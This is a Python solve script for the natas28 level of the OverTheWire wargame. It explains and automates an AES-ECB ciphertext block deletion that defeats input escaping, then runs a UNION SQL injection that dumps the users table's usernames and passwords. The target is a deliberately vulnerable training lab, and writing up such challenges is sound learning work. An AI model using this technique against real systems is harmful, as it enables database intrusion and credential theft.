#!/usr/bin/env python3
# natas28: the search form encrypts your query with AES-128-ECB (then base64/url),
# escaping it with mysql_real_escape_string BEFORE encryption, and search.php
# decrypts the ciphertext and runs SELECT ... LIKE '%<query>%'. ECB leaks block
# structure: the plaintext is a fixed 38-byte prefix, then your (escaped) input,
# then a 29-byte suffix. A raw ' is escaped to \', so to inject we smuggle a clean
# quote using an ECB block-delete:
#   input = 'A'*25 + "'" + <sql>
#   after escaping: 'A'*25 + '\' + "'" + <sql>
#   block layout: block2 (bytes 32-47) = 6 prefix bytes + 'A'*10
#                 block3 (bytes 48-63) = 'A'*15 + '\'   <-- delete this ciphertext block
#                 block4+ starts with the real "'" + <sql>
# Deleting ciphertext block3 removes the padding A's and the escaping backslash,
# so the decrypted query becomes  ...LIKE '%AAAAAAAAAA' <sql>  -- the quote closes
# the string cleanly and <sql> (a UNION, 1 column) runs. We UNION the users table.
import sys, re, urllib.request, urllib.parse, base64, urllib.error

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas28_password>")
AUTH = base64.b64encode(f'natas28:{PW}'.encode()).decode()
IDX  = 'http://natas28.natas.labs.overthewire.org/index.php'
SRCH = 'http://natas28.natas.labs.overthewire.org/search.php/'

class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k): return None
OP = urllib.request.build_opener(NoRedir())

def _req(r):
    for _ in range(4):
        try:
            return OP.open(r, timeout=15)
        except urllib.error.HTTPError as e:
            return e
        except Exception:
            pass
    return None

def encrypt(query):
    data = urllib.parse.urlencode({'query': query}).encode()
    r = urllib.request.Request(IDX, data=data); r.add_header('Authorization', 'Basic ' + AUTH)
    loc = _req(r).headers.get('Location', '')
    return base64.b64decode(urllib.parse.unquote(re.search(r'query=([^\s]+)', loc).group(1)))

def submit(ct):
    q = urllib.parse.quote(base64.b64encode(ct).decode())
    r = urllib.request.Request(SRCH + '?query=' + q); r.add_header('Authorization', 'Basic ' + AUTH)
    return _req(r).read().decode(errors='replace')

def inject(sql):
    ct = encrypt('A'*25 + "'" + sql)
    return submit(ct[:48] + ct[64:])          # delete block3 (the 15 A's + backslash)

body = inject(" UNION SELECT group_concat(username,0x3a,password separator 0x0a) FROM users -- -")
m = re.search(r'natas29:([A-Za-z0-9]+)', body)
print(m.group(1) if m else 'NOT FOUND')
